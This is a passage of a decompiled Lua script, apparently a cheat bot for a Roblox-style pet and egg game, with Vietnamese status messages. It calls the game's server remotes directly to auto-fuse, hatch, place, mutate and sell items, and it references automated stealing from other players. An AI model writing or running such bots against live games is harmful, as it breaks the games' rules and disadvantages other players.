	tbl14.Rates[str] = v2
	return v2
end

tbl14.Tier = function(arg)
	local Rarity = tbl4.Require("Data.Rarity")

	if Rarity then
		Rarity = type(Rarity.Rarities) == "table" and Rarity.Rarities[tostring(arg)]
	end

	if type(Rarity) == "table" then
		return tonumber(Rarity.Rank) or tbl4.Rank(tostring(arg))
	end
	return nil
end

tbl14.Within = function(arg, arg2, arg3)
	local v = tbl14.Tier(arg)

	if not v then
		return false
	end

	if arg2 and v < (tbl14.Tier(arg2) or math.huge) then
		return false
	end

	if arg3 and v > (tbl14.Tier(arg3) or -math.huge) then
		return false
	end

	return true
end

tbl14.Halloween = function(arg)
	if not tbl14.Spooky then
		local spooky = {}
		local HalloweenPets = tbl4.Require("Data.HalloweenPets")
		local v = pairs
		local v2, tbl26

		if type(HalloweenPets) == "table" then
			local v3 = HalloweenPets
			v2 = v
			tbl26 = v3 or {}
		else
			v2 = v
			tbl26 = {}
		end

		for k in v2(tbl26) do
			spooky[tostring(k)] = true
		end

		for _, v3 in ipairs(tbl14.Extra) do
			spooky[v3] = true
		end

		tbl14.Spooky = spooky
	end

	local str = tostring(arg)
	return tbl14.Spooky[str] == true or str:find("Halloween", 1, true) ~= nil
end

tbl14.Kept = function(arg, arg2)
	if arg2 and type(tbl17.Protected) == "function" then
		local ok, result = pcall(tbl17.Protected, arg2)

		if ok and result then
			return true
		end
	end

	local v, v2, v3 = ipairs(tbl14.Keeps)

	for _, v6 in v, v2, v3 do
		local ok, result = pcall(v6, arg)

		if ok and result then
			return true
		end
	end

	return false
end

tbl14.Equipped = function(arg)
	local tbl26 = {}
	local v = pairs
	local equippedAssets

	if type(arg.EquippedAssets) == "table" then
		equippedAssets = arg.EquippedAssets or {}
	else
		equippedAssets = {}
	end

	local v2, v3, v4 = v(equippedAssets)

	for k, v7 in v2, v3, v4 do
		local flag = type(v7) == "string"
		local str, v8, v9, v10, v11

		if flag then
			str = v7
		else
			str = flag
		end

		str = str or tostring(k)
		tbl26[str] = true
	end

	return tbl26
end

tbl14.Ranked = function(arg)
	local tbl26 = {}
	local v = pairs
	local inventory

	if type(arg.Inventory) == "table" then
		inventory = arg.Inventory or {}
	else
		inventory = {}
	end

	for k, v2 in v(inventory) do
		if type(v2) == "table" and v2.Category then
			table.insert(tbl26, {
				Uid = tostring(k),
				Item = v2,
				Income = tbl14.Rate(v2.Category, v2.Scale, v2.Mutations),
			})
		end
	end

	table.sort(tbl26, function(arg2, arg3)
		return arg2.Income > arg3.Income
	end)

	return tbl26
end

tbl14.Guarded = function(arg, arg2, arg3)
	local item = arg.Item
	if arg2 <= tbl.KeepBest then
		return true
	end

	if arg3[arg.Uid] then
		return true
	end

	if item.IsFavorite == true then
		return true
	end

	if item.InFuse == true then
		return true
	end
	return table.find(tbl.KeepSpecies, tostring(item.Category)) ~= nil
end

tbl14.EquipBest = function()
	local ranked = tbl14.Ranked
	local v = tbl5.Get()
	local v2 = ranked(v)
	local n = #v2
	local uid

	if v2[1] then
		uid = v2[1].Uid or ""
	else
		uid = ""
	end

	local str = n .. ":" .. uid
	local v3

	if str == tbl14.EquipMark then
		v3 = str
		if os.clock() - (tbl14.EquipAt or 0) < 120 then
			return
		end
	else
		v3 = str
	end

	local WearBest, v4, v5 = tbl3.Invoke("RF/Haul/WearBest", 5)
	tbl14.EquipMark = v3
	tbl14.EquipAt = os.clock()
	local v6 = tbl14
	local v7, v8, v9, v10, v11, v12, str2, v13, v14

	if WearBest then
		local v15 = v4
		local v16 = v5
		local v17 = v6

		if v15 == false then
			v7 = v15
			v8 = v16
			v9 = v17
			v10 = tostring

			if v8 then
				v7 = v8
				v11 = v9
				v12 = v10
			else
				v11 = v9
				v12 = v10
			end

			str2 = "Chưa mặc được: " .. v12(v7)
			v13 = v11
			v14 = str2
		else
			local str3 = "Đã mặc thú tốt nhất (" .. #v2 .. " thú)"
			v13 = v17
			v14 = str3
		end
	else
		v7 = v4
		v8 = v5
		v9 = v6
		v10 = tostring

		if v8 then
			v7 = v8
			v11 = v9
			v12 = v10
		else
			v11 = v9
			v12 = v10
		end

		str2 = "Chưa mặc được: " .. v12(v7)
		v13 = v11
		v14 = str2
	end

	v13.EquipNote = v14
end

tbl14.Favorable = function(arg, arg2)
	if type(arg2) ~= "table" then
		return false
	end

	if arg2.IsFavorite == true then
		return false
	end

	if os.clock() - (tbl14.Faved[arg] or -math.huge) < 60 then
		return false
	end

	if table.find(tbl.FavoriteSpecies, tostring(arg2.Category)) then
		return true
	end

	if tbl.FavoriteMutated and tbl14.Mutations(arg2.Mutations) ~= "" then
		return true
	end

	local favoriteMinRarity = tbl.FavoriteMinRarity
	return tbl14.Within(tbl4.RarityOf(arg2.Category), favoriteMinRarity, nil)
end

tbl14.Favorite = function()
	local inventory = tbl5.Get().Inventory
	local v = pairs
	local v2, tbl26

	if type(inventory) == "table" then
		local v3 = inventory
		v2 = v
		tbl26 = v3 or {}
	else
		v2 = v
		tbl26 = {}
	end

	local v3, v4, v5 = v2(tbl26)
	local n = 0

	for k, v6 in v3, v4, v5 do
		if n < 25 and tbl.AutoFavorite and tbl14.Favorable(tostring(k), v6) then
			tbl3.Fire("RE/PetSatchel/WriteFavourite", k, true)
			tbl14.Faved[tostring(k)] = os.clock()
			task.wait(0.12)
			n += 1
		end
	end

	if n == 0 then
		return
	end
	tbl2.Count("Favorited", n)
	tbl2.Say("Đã thích " .. n .. " thú")
end

tbl14.Fusable = function(arg, arg2, arg3)
	if tbl14.Guarded(arg, arg2, arg3) then
		return false
	end
	local item = arg.Item

	if tbl14.Mutations(item.Mutations) ~= "" then
		return false
	end

	if tbl14.Halloween(item.Category) then
		return false
	end
	local species = tbl4.Species and tbl4.Species[tostring(item.Category)]

	if not species then
		return false
	end

	if species.CannotFuse then
		return false
	end
	return tbl14.Within(species.Rarity, nil, tbl.FuseMaxRarity)
end

tbl14.FuseGroup = function(arg)
	local v = tbl14.Equipped(arg)
	local v2 = tbl14.Ranked(arg)
	local tbl26 = {}
	local n = #v2 + 0 - -1
	local n2 = 1
	local n3 = -1

	while true do
		local v3 = n

		if not (n + n3 >= n2) then
			break
		end

		n += n3
		local n5 = v3 + n3
		local v4 = v2[n5]

		if tbl14.Fusable(v4, n5, v) then
			local v5 = n
			local v6 = n2
			local v7 = n3

			local v9 = v4
			local v10 = v5
			local v11 = v6
			local v12 = v7

			local str = tostring(v9.Item.Category)
			local v14 = tbl26[str]
			local v15, v16, v17, tbl27, v18, v19, v20, v21

			if v14 then
				local v22 = tbl26
				local v23 = v10
				local v24 = v11
				local v25 = v12

				v15 = v9
				v16 = v22
				v17 = str
				tbl27 = v14
				v18 = v23
				v19 = v24
				v20 = v25
			else
				local v22 = v10
				local v23 = v11

				v17 = str
				local v25 = tbl26
				local v26 = v12
				v15 = v9
				v16 = v25
				tbl27 = {}
				v18 = v22
				v19 = v23
				v20 = v26
			end

			v16[v17] = tbl27
			table.insert(v16[v17], v15.Uid)
			tbl26 = v16
			n = v18
			n2 = v19
			n3 = v20
		end
	end

	local v3, v4, v5 = pairs(tbl26)
	local tbl27 = nil

	for k, v8 in v3, v4, v5 do
		if #v8 >= 3 then
			if tbl27 then
				if #v8 > #tbl27.Uids then
					tbl27 = { Name = k, Uids = v8 }
				end
			else
				tbl27 = { Name = k, Uids = v8 }
			end
		end
	end

	return tbl27
end

tbl14.Reveal = function()
	local FinishReveal, v, v2 = tbl3.Invoke("RF/Fusery/FinishReveal", 5)
	local v3, v4

	if FinishReveal then
		v3 = v
		v4 = v2
		if v3 ~= false then
			return true
		end
	else
		v3 = v
		v4 = v2
	end

	local v5 = tbl14
	local v6 = tostring
	local v7 = v4
	local v8, v9, v10

	if v7 then
		v8 = v5
		v9 = v6
		v10 = v7
	else
		local v11 = v3
		v8 = v5
		v9 = v6
		v10 = v11
	end

	v8.FuseNote = "Chưa nhận được trứng ghép: " .. v9(v10)
	tbl14.FuseWait = os.clock() + 10
	return false
end

tbl14.Fuse = function()
	local v = tbl5.Get()

	if v.FusionLocked == true then
		if type(v.FusionEggReward) == "table" then
			tbl14.FuseNote = "Đang nhận trứng ghép"
			tbl14.Reveal()
			return
		end

		tbl14.FuseNote = "Máy đang ghép"
		return
	end

	local v2 = tbl14.FuseGroup(v)

	if v2 then
		local v3 = pairs
		local v4, tbl26

		if type(v.FusionSlots) == "table" then
			local fusionSlots = v.FusionSlots

			if fusionSlots then
				v4 = v3
				tbl26 = fusionSlots
			else
				v4 = v3
				tbl26 = {}
			end
		else
			v4 = v3
			tbl26 = {}
		end

		for _, v5 in v4(tbl26) do
			tbl3.Invoke("RF/Fusery/EjectPet", 5, v5)
		end

		local n = 3
		local n2 = 1

		local n4 = 0 + n2
		local n5 = 0 + n2
		local v5, v6

		while true do
			local LoadPet, v7, v8 = tbl3.Invoke("RF/Fusery/LoadPet", 5, v2.Uids[n5])

			if LoadPet then
				local v9 = n4
				local v10 = n
				local v11 = n2

				v5 = v8
				v6 = v7
				local v13 = v9
				local v14 = v10
				local v15 = v11

				if v6 == false then
					break
				end
				local v17 = v13
				n = v14
				n2 = v15

				local v18 = v17

				if v17 + n2 <= n then
					n4 = v17 + n2
					n5 = v18 + n2
					continue
				end

				local BeginFuse, v19, v20 = tbl3.Invoke("RF/Fusery/BeginFuse", 5)
				local v21

				if BeginFuse then
					v21 = v20

					if v19 ~= false then
						tbl14.Reveal()
						local now = os.clock()

						while os.clock() - now < 2 do
							if (tbl5.Get().Inventory or {})[v2.Uids[1]] then
								tbl5.Cache = nil
								task.wait(0.1)
								continue
							end

							break
						end

						tbl2.Count("Fused")
						tbl14.FuseNote = "Đã ghép 3 " .. v2.Name .. " (tổng " .. (tbl2.Stats.Fused or 0) .. ")"
						tbl2.Say(tbl14.FuseNote)
						return
					end
				else
					v21 = v20
				end

				local v22 = tbl14
				local name = v2.Name
				local v23 = tostring
				local v24 = v21
				local v25, v26, v27, v28

				if v24 then
					v25 = v22
					v26 = name
					v27 = v23
					v28 = v24
				else
					local v29 = v19
					v25 = v22
					v26 = name
					v27 = v23
					v28 = v29
				end

				v25.FuseNote = "Không ghép được " .. v26 .. ": " .. v27(v28)
				tbl14.FuseWait = os.clock() + 20
				return
			else
				v5 = v8
				v6 = v7
				break
			end
		end

		local v7 = tbl14
		local name = v2.Name
		local v8 = tostring
		local v9 = v5
		local v10, v11, v12, v13

		if v9 then
			v10 = v7
			v11 = name
			v12 = v8
			v13 = v9
		else
			local v14 = v6
			v10 = v7
			v11 = name
			v12 = v8
			v13 = v14
		end

		v10.FuseNote = "Không nạp được " .. v11 .. ": " .. v12(v13)
		tbl14.FuseWait = os.clock() + 20
		return
	end

	tbl14.FuseNote = "Chưa có 3 thú cùng loài tới "
		.. tbl.FuseMaxRarity
		.. " (đã bỏ qua thú được bảo vệ)"
	tbl14.FuseWait = os.clock() + 5
end

tbl13.Grid = function()
	if tbl13.Spots then
		return tbl13.Spots
	end
	local spots = {}
	local n = 24
	local n2 = 6
	local n3 = -30 + n2
	local n4 = -30 + n2

	while true do
		local n5 = 24
		local n6 = 6
		local n7 = -24 + n6
		local n8 = -24 + n6

		while true do
			table.insert(spots, Vector3.new(n4, 0, n8))
			local v = n7

			if not (n7 + n6 <= n5) then
				break
			end

			n7 += n6
			n8 = v + n6
		end

		local v = n3

		if n3 + n2 <= n then
			n3 += n2
			n4 = v + n2
			continue
		end

		break
	end

	table.sort(spots, function(arg, arg2)
		return arg.Magnitude < arg2.Magnitude
	end)

	tbl13.Spots = spots
	return spots
end

tbl13.Spot = function(arg)
	local localCFrame = type(arg) == "table" and arg.LocalCFrame
	if typeof(localCFrame) == "CFrame" then
		return Vector3.new(localCFrame.X, 0, localCFrame.Z)
	end

	if type(localCFrame) == "table" and tonumber(localCFrame[1]) and tonumber(localCFrame[3]) then
		return Vector3.new(localCFrame[1], 0, localCFrame[3])
	end

	return nil
end

tbl13.Clear = function(arg, arg2)
	for _, v in ipairs(arg2) do
		if (v - arg).Magnitude < 6 then
			return false
		end
	end

	return true
end

tbl13.Free = function(arg)
	for _, v in ipairs(tbl13.Grid()) do
		if tbl13.Clear(v, arg) then
			return v
		end
	end

	return nil
end

tbl13.Capacity = function(arg)
	local n = tonumber(arg.BaseUpgradeLevel) or 0

	if tbl13.Learned and tbl13.Learned.Level == n then
		return tbl13.Learned.Cap
	end

	local Bases = tbl4.Require("Data.Bases")
	local flag = type(Bases) == "table"
	local bases

	if flag then
		bases = Bases.BASES or Bases.Directory
	else
		bases = flag
	end

	local flag2 = type(bases) == "table" and bases[n]
	local n2

	if type(flag2) == "table" then
		local v = tonumber
		local maxEggs = flag2.MaxEggs
		local v2, v3

		if maxEggs then
			v2 = v
			v3 = maxEggs
		else
			local maxPlacedEggs = flag2.MaxPlacedEggs

			if maxPlacedEggs then
				v2 = v
				v3 = maxPlacedEggs
			else
				local eggCapacity = flag2.EggCapacity

				if eggCapacity then
					v2 = v
					v3 = eggCapacity
				else
					local eggSlots = flag2.EggSlots
					v2 = v
					v3 = eggSlots
				end
			end
		end

		n2 = v2(v3) or 30
	else
		n2 = 30
		return n2
	end

	return n2
end

tbl13.Eggs = function(arg)
	local tbl26 = {}
	local v = pairs
	local eggInventory

	if type(arg.EggInventory) == "table" then
		eggInventory = arg.EggInventory or {}
	else
		eggInventory = {}
	end

	local v2, v3, v4 = v(eggInventory)

	for k, v7 in v2, v3, v4 do
		if type(v7) == "table" and v7.AssetCategory then
			local insert = table.insert

			local tbl27 = {
				Uid = tostring(k),
				Record = v7,
				Placed = type(v7.Placement) == "table",
				Income = tbl14.Rate(v7.AssetCategory, v7.AssetScale, v7.Mutations),
				Rarity = tbl4.RarityOf(v7.AssetCategory),
			}

			local v8 = tbl14.Tier(tbl4.RarityOf(v7.AssetCategory))
			local v9, v10, rank, v11, v12, v13, v14

			if v8 then
				v9 = insert
				v10 = tbl27
				rank = v8
			else
				v9 = insert
				v10 = tbl27

				rank = -1
			end

			v10.Rank = rank
			v9(tbl26, v10)
		end
	end

	return tbl26
end

tbl13.Placeable = function(arg, arg2)
	if #tbl.PlaceRarities > 0 and not table.find(tbl.PlaceRarities, arg.Rarity) then
		return false
	end

	if arg2 > 0 and arg.Income < arg2 then
		return false
	end

	return not tbl14.Kept(arg.Record, arg.Uid)
end

tbl13.Hatchable = function(arg)
	if arg.Rank >= 0 and arg.Rank < (tbl14.Tier(tbl.HatchMinRarity) or 0) then
		return false
	end

	if os.clock() < (tbl13.HatchWait[arg.Uid] or 0) then
		return false
	end
	local EggState = tbl4.Require("Client.EggState")

	local ok, result = pcall(function()
		return EggState.IsReadyToHatch(arg.Uid)
	end)

	if ok then
		local v = result
		if v ~= nil then
			return v == true
		end
	end

	return true
end

tbl13.Mutable = function(arg)
	local mutationPick = tbl.MutationPick
	if arg.Record.BaseMutation == mutationPick then
		return false
	end
	return table.find(string.split(tbl14.Mutations(arg.Record.Mutations), ","), mutationPick) == nil
end

tbl13.Plan = function()
	if tbl13.Cached then
		local cachedAt = tbl13.CachedAt
		if os.clock() - cachedAt < 1 then
			return tbl13.Cached
		end
	end

	local v = tbl5.Get()
	local Eggs = tbl4.Require("Shared.Types.Eggs")
	local v2 = tbl4.Parse(tbl.PlaceMinValue)
	local tbl26 = { Placed = 0, Cap = tbl13.Capacity(v), Bag = 0 }
	local v3 = tonumber
	local v4 = Eggs
	local v5, v6, v7, maxInventory

	if v4 then
		v5 = v2
		v6 = tbl26
		v7 = v3
		maxInventory = v4.MAX_INVENTORY
	else
		v5 = v2
		v6 = tbl26
		v7 = v3
		maxInventory = v4
	end

	v6.BagCap = v7(maxInventory) or 115
	v6.Queue = {}
	v6.Keep = {}
	v6.Ready = {}
	v6.Mutate = {}
	v6.Taken = {}
	v6.Waiting = 0
	local v8, v9, v10 = ipairs(tbl13.Eggs(v))
	local v11 = v5
	local v12 = v6
	local tbl27 = {}

	for _, v13 in v8, v9, v10 do
		v12.Bag = v12.Bag + 1

		if v13.Placed then
			v12.Placed = v12.Placed + 1
			local v14 = tbl13.Spot(v13.Record.Placement)

			if v14 then
				table.insert(v12.Taken, v14)
			end

			if tbl.AutoHatch and tbl13.Hatchable(v13) then
				table.insert(v12.Ready, v13)
			end

			if tbl.AutoMutation and tbl13.Mutable(v13) then
				local v15 = v12
				local v16 = tbl27
				local v17 = v15
				table.insert(v17.Mutate, v13)
				local v18 = v16
				v12 = v17
				tbl27 = v18
			end
		elseif tbl13.Placeable(v13, v11) then
			table.insert(tbl27, v13)
		end
	end

	local v13 = v12
	local v14 = tbl27
	local flag = tbl.PlacePriority == "Rarity"

	table.sort(v14, function(arg, arg2)
		if flag and arg.Rank ~= arg2.Rank then
			return arg.Rank > arg2.Rank
		end

		return arg.Income > arg2.Income
	end)

	table.sort(v13.Mutate, function(arg, arg2)
		return arg.Income > arg2.Income
	end)

	v13.Waiting = #v14
	local n = math.min(#v14, math.max(v13.Cap - v13.Placed, 0))

	for i = 1, n do
		local v15 = v13
		local v16 = v14
		local v17 = v15
		table.insert(v17.Queue, v16[i])
		v17.Keep[v16[i].Uid] = true
		local v18 = v16
		v13 = v17
		v14 = v18
	end

	tbl13.Cached = v13
	tbl13.CachedAt = os.clock()
	return v13
end

tbl13.ToolIn = function(arg)
	if not arg then
		return nil
	end

	local v, v2, v3 = ipairs(arg:GetChildren())

	for _, v6 in v, v2, v3 do
		if v6:IsA("Tool") and v6:GetAttribute("ItemType") == "MutationConsumable" then
			local attribute = v6:GetAttribute("MutationId")
			local str, v7, v8, v9, v10

			if attribute then
				str = attribute
			else
				str = "Boss"
			end

			if str == tbl.MutationPick then
				return v6
			end
		end
	end

	return nil
end

tbl13.Tool = function()
	local localPlayer = Players.LocalPlayer
	return tbl13.ToolIn(localPlayer.Character) or tbl13.ToolIn(localPlayer:FindFirstChild("Backpack"))
end

tbl13.Due = function(arg)
	if tbl.PlaceAfterSteals <= 0 then
		return true
	end

	if not tbl.AutoSteal then
		return true
	end

	if arg.Bag >= arg.BagCap - 5 then
		return true
	end
	return (tbl2.Stats.Delivered or 0) - tbl13.Mark >= tbl.PlaceAfterSteals
end

tbl13.Idle = function(arg)
	local tbl26 = {}

	if tbl.AutoPlace then
		local insert = table.insert
		local str

		if arg.Waiting == 0 then
			str = "không có trứng hợp lệ để đặt"
		else
			str = "nhà đầy " .. arg.Placed .. "/" .. arg.Cap
		end

		insert(tbl26, str)
	end

	if tbl.AutoHatch then
		local insert = table.insert
		local str

		if arg.Placed == 0 then
			str = "chưa có trứng trên nhà"
		else
			str = "chưa có trứng chín"
		end

		insert(tbl26, str)
	end

	if tbl.AutoMutation then
		local insert = table.insert
		local str

		if #arg.Mutate == 0 then
			str = "mọi trứng đã có đột biến " .. tbl.MutationPick
		else
			str = "hết thuốc " .. tbl.MutationPick
		end

		insert(tbl26, str)
	end

	return table.concat(tbl26, " · ")
end

tbl13.Blocker = function()
	if tbl11.Carrying then
		return "Đang cầm trứng"
	end
	local retryAt = tbl13.RetryAt
	if os.clock() < retryAt then
		return tbl13.Note .. " (thử lại sau " .. math.ceil(tbl13.RetryAt - os.clock()) .. "s)"
	end

	if Players.LocalPlayer:GetAttribute("RaceId") then
		return "Đang trong cuộc đua"
	end

	if not tbl6.Alive() then
		return "Đang chờ hồi sinh"
	end

	if not tbl6.Plot() then
		return "Không tìm thấy nhà của bạn"
	end

	local v = tbl13.Plan()
	local flag = tbl.AutoPlace and #v.Queue > 0
	local flag2 = tbl.AutoHatch and #v.Ready > 0
	local flag3 = tbl.AutoMutation and #v.Mutate > 0 and tbl13.Tool() ~= nil

	if not flag then
		local v2 = flag3

		if not flag2 and not v2 then
			return tbl13.Idle(v)
		end
	end

	if tbl13.Due(v) then
		return nil
	end
	return "Chờ cướp thêm "
		.. tbl.PlaceAfterSteals - (tbl2.Stats.Delivered or 0) - tbl13.Mark
		.. " trứng rồi về nhà"
end

tbl13.Wants = function()
	if not tbl.AutoPlace and not tbl.AutoHatch and not tbl.AutoMutation then
		tbl13.Reason = nil
		return false
	end

	tbl13.Reason = tbl13.Blocker()
	return tbl13.Reason == nil
end

tbl13.Fail = function(note, arg)
	tbl13.Note = note
	tbl13.RetryAt = os.clock() + arg
	tbl2.Say(note)
end

tbl13.HatchOne = function(arg)
	tbl13.HatchWait[arg.Uid] = os.clock() + 30
	local str = tostring(arg.Record.AssetCategory)
	local AskHatch, v, v2 = tbl3.Invoke("RF/EggWorld/AskHatch", 5, arg.Uid)
	local v3

	if AskHatch then
		v3 = v2

		if v then
			task.wait(0.8)
			tbl3.Invoke("RF/EggWorld/AskFinishHatch", 5, arg.Uid)
			tbl2.Count("Hatched")
			tbl2.Say("Đã nở " .. str)
			return true
		end
	else
		v3 = v2
	end

	local v4 = tostring
	local v5

	if v3 then
		local v6 = v3
		v5 = v4
		v = v6
	else
		v5 = v4
	end

	local v6 = v5(v)

	if v6:lower():find("not ready", 1, true) then
		tbl13.HatchWait[arg.Uid] = os.clock() + 60
	end

	tbl13.Note = "Chưa nở được " .. str .. ": " .. v6
	return false
end

tbl13.Hatch = function(arg)
	if not tbl.AutoHatch then
		return 0
	end

	local n = 0

	for _, v in ipairs(tbl13.Plan().Ready) do
		if not tbl.AutoHatch then
			return n
		end

		if tbl11.Carrying then
			return n
		end

		if os.clock() - arg > 35 then
			return n
		end

		if tbl13.HatchOne(v) then
			n += 1
		end

		continue
	end

	return n
end

tbl13.Ask = function(arg, arg2)
	local AskPlaceEgg, v, v2 =
		tbl3.Invoke("RF/EggWorld/AskPlaceEgg", 5, { Uid = arg.Uid, LocalCFrame = CFrame.new(arg2.X, 0, arg2.Z) })
	local v3, v4

	if AskPlaceEgg then
		v3 = v
		v4 = v2
		if v3 then
			return "placed", ""
		end
	else
		v3 = v
		v4 = v2
	end

	local lower = string.lower
	local v5 = tostring
	local v6 = v4
	local v7, v8, v9

	if v6 then
		v7 = lower
		v8 = v5
		v9 = v6
	else
		local v10 = v3
		v7 = lower
		v8 = v5
		v9 = v10
	end

	return "failed", v7(v8(v9))
end

tbl13.TrySpot = function(arg, arg2, arg3)
	local v = arg3.CFrame:PointToWorldSpace(arg2)
	local v2 = tbl6.Root()

	if not v2 then
		return "dead"
	end

	if ((v2.Position - v) * Vector3.new(1, 0, 1)).Magnitude > 8 then
		tbl7.Walk(v, 6)
	end

	local v3, v4 = tbl13.Ask(arg, arg2)
	local v5, v6

	if v3 == "placed" then
		v5 = v3
		v6 = v4
	elseif v4:find("closer", 1, true) then
		tbl7.Walk(v, 4)
		v5, v6 = tbl13.Ask(arg, arg2)
	else
		v5 = v3
		v6 = v4
	end

	if v5 == "placed" then
		return "placed"
	end
	local v7 = v6
	if v7:find("too many", 1, true) then
		return "full"
	end

	if v7:find("too close", 1, true) then
		return "close"
	end
	tbl13.Note = "Không đặt được " .. tostring(arg.Record.AssetCategory) .. ": " .. v7
	return "failed"
end

tbl13.PlaceOne = function(arg, arg2, arg3)
	local n = 8
	local n2 = 1

	local n4 = 0 + n2

	while true do
		local v = tbl13.Free(arg2)

		if not v then
			break
		end

		local v2 = n4
		local v3 = n
		local v4 = n2

		local v6 = v
		local v7 = v2
		local v8 = v3
		local v9 = v4

		local v11 = tbl13.TrySpot(arg, v6, arg3)
		local v12

		if v11 == "placed" then
			local v13 = v6
			v12 = v11
			table.insert(arg2, v13)
		else
			local v13 = v7
			local v14 = v8
			local v15 = v9

			local v17 = v11
			local v18 = v13
			local v19 = v14
			local v20 = v15

			if v17 == "close" then
				table.insert(arg2, v6)
				v12 = v17
				v7 = v18
				v8 = v19
				v9 = v20
			else
				v12 = v17
				v7 = v18
				v8 = v19
				v9 = v20
			end
		end

		if v12 == "placed" then
			tbl2.Count("Placed")
			tbl2.Say("Đã đặt " .. tostring(arg.Record.AssetCategory))
			return "placed"
		end

		if v12 ~= "close" then
			return v12
		end

		local v13 = v7
		n = v8
		n2 = v9

		if v13 + n2 <= n then
			n4 = v13 + n2
			continue
		end
		tbl13.Note = "Không tìm được chỗ trống đủ xa trứng khác"
		return "failed"
	end

	return "nospot"
end

tbl13.Place = function(arg)
	if not tbl.AutoPlace then
		return 0
	end

	tbl13.Cached = nil
	local v = tbl13.Plan()
	local v2, v3, v4 = ipairs(v.Queue)
	local n = 0

	local exitTo = nil

	for _, v7 in v2, v3, v4 do
		local autoPlace = tbl.AutoPlace
		local flag, v8, v9, v10, v11

		if autoPlace then
			flag = not tbl11.Carrying
		else
			flag = autoPlace
		end

		flag = flag and tbl13.PlaceOne(v7, v.Taken, arg) or "off"

		if flag == "full" then
			exitTo = 1
			break
		elseif flag == "nospot" then
			exitTo = 2
			break
		elseif flag == "placed" then
			n += 1
		else
			exitTo = 3
			break
		end
	end

	if exitTo == 1 then
		tbl13.Learned = { Level = tonumber(tbl5.Get().BaseUpgradeLevel) or 0, Cap = v.Placed + n }
		tbl13.Note = "Nhà đã đầy (" .. v.Placed + n .. " trứng), nâng nhà để đặt thêm"
	elseif exitTo == 2 then
		tbl13.Note = "Hết chỗ trống cách nhau đủ xa"
	end

	return n
end

tbl13.MutateOne = function(arg, arg2)
	local v = tbl6.Humanoid()

	if not v then
		return false
	end

	if arg.Parent ~= Players.LocalPlayer.Character then
		v:EquipTool(arg)
		task.wait(0.3)
	end

	local AskUseMutationConsumable, v2, v3 = tbl3.Invoke("RF/BossMastery/AskUseMutationConsumable", 5, arg2.Uid)

	if not AskUseMutationConsumable then
		return false
	end

	local v4 = v2
	local v5 = v3
	local str = tostring(arg2.Record.AssetCategory)

	if type(v4) == "table" and v4.Success == true then
		tbl2.Count("Mutated")
		tbl2.Say("Đột biến thành công " .. str)
		return true
	end

	local v6 = tbl13
	local v7 = tostring
	local v8, v9, v10, v11, v12, v13

	if type(v4) == "table" then
		local message = v4.Message

		if message then
			v8 = str
			v9 = v6
			v10 = v7
			v11 = message
		else
			local reason = v4.Reason

			if reason then
				v8 = str
				v9 = v6
				v10 = v7
				v11 = reason
			else
				v12 = v5

				if v12 then
					v8 = str
					v9 = v6
					v10 = v7
					v11 = v12
				else
					v13 = v4
					v8 = str
					v9 = v6
					v10 = v7
					v11 = v13
				end
			end
		end
	else
		v12 = v5

		if v12 then
			v8 = str
			v9 = v6
			v10 = v7
			v11 = v12
		else
			v13 = v4
			v8 = str
			v9 = v6
			v10 = v7
			v11 = v13
		end
	end

	v9.Note = "Đột biến " .. v8 .. " chưa ăn: " .. v10(v11)
	return true
end

tbl13.Mutate = function()
	if not tbl.AutoMutation then
		return 0
	end

	tbl13.Cached = nil
	local mutate = tbl13.Plan().Mutate
	local n = 0
	local n2 = math.min(#mutate, 10)
	local n3 = 0
	local n4 = n2 + 0
	local n5 = 1

	local v

	while true do
		local v2 = n3

		if not (n3 + n5 <= n4) then
			v = n
			break
		end

		local n7 = n3 + n5
		local n8 = v2 + n5
		local autoMutation = tbl.AutoMutation
		local v3, v4, v5, v6, v7

		if autoMutation then
			local v8 = n7
			local v9 = n4
			local v10 = n5

			v3 = tbl13.Tool()
			v4 = v8
			v5 = v9
			v6 = v10
		else
			local v8 = n7
			local v9 = n4
			local v10 = n5

			v3 = autoMutation
			v4 = v8
			v5 = v9
			v6 = v10
		end

		if v3 then
			if tbl13.MutateOne(v3, mutate[n8]) then
				n3 = v4
				n4 = v5
				n5 = v6

				n += 1
			else
				n3 = v4
				n4 = v5
				n5 = v6
			end

			continue
		end

		v = n
		break
	end

	local v2 = tbl6.Humanoid()

	if v2 then
		v2:UnequipTools()
	end

	return v
end

tbl13.Trip = function()
	local centerPoint = tbl6.Plot()
	centerPoint = centerPoint and centerPoint:FindFirstChild("CenterPoint")

	if not centerPoint then
		return tbl13.Fail("Không tìm thấy nhà của bạn", 30)
	end

	if not tbl6.Root() then
		return
	end

	if not tbl12.Off() then
		return tbl13.Fail("Chưa rời máy chạy được, thử lại sau", 10)
	end

	tbl2.Say("Về nhà chăm trứng")
	local v = tbl6.Root()

	if not v then
		return
	end

	if ((v.Position - centerPoint.Position) * Vector3.new(1, 0, 1)).Magnitude > 12 then
		local v2 = tbl7.GoTo(centerPoint.Position, nil, {
			Slack = 4,
			Budget = 45,
			Abort = function()
				local carrying = tbl11.Carrying

				if not carrying then
					carrying = not (tbl.AutoPlace or tbl.AutoHatch or tbl.AutoMutation)
				end

				return carrying
			end,
		})

		if v2 ~= "arrived" then
			return tbl13.Fail("Chưa về tới nhà (" .. tostring(v2) .. ")", 15)
		end
	end

	local note = tbl13.Note
	local n = tbl13.Hatch(os.clock()) + tbl13.Place(centerPoint) + tbl13.Mutate()
	tbl5.Cache = nil
	tbl13.Cached = nil

	if n > 0 then
		local v2 = n
		tbl13.Mark = tbl2.Stats.Delivered or 0
		tbl13.Note = "Xong chuyến về nhà: " .. v2 .. " việc"
		return
	end

	tbl13.RetryAt = os.clock() + 20
	if tbl13.Note ~= note then
		return
	end

	tbl13.Note = "Về nhà nhưng chưa làm được việc nào"
	return
end

tbl15.PetSellable = function(arg, arg2, arg3, arg4)
	if tbl14.Guarded(arg, arg2, arg3) then
		return false
	end

	if os.clock() - (tbl15.Sent[arg.Uid] or -math.huge) < 15 then
		return false
	end
	local item = arg.Item

	if tbl.KeepMutated and tbl14.Mutations(item.Mutations) ~= "" then
		return false
	end

	if tbl.KeepHalloween and tbl14.Halloween(item.Category) then
		return false
	end

	if arg4 > 0 and arg.Income >= arg4 then
		return false
	end

	local sellMaxRarity = tbl.SellMaxRarity
	return tbl14.Within(tbl4.RarityOf(item.Category), nil, sellMaxRarity)
end

tbl15.EggSellable = function(arg, arg2, arg3)
	if arg.Placed then
		return false
	end

	if arg2[arg.Uid] then
		return false
	end

	if os.clock() - (tbl15.Sent[arg.Uid] or -math.huge) < 15 then
		return false
	end
	local record = arg.Record
	if table.find(tbl.KeepSpecies, tostring(record.AssetCategory)) then
		return false
	end

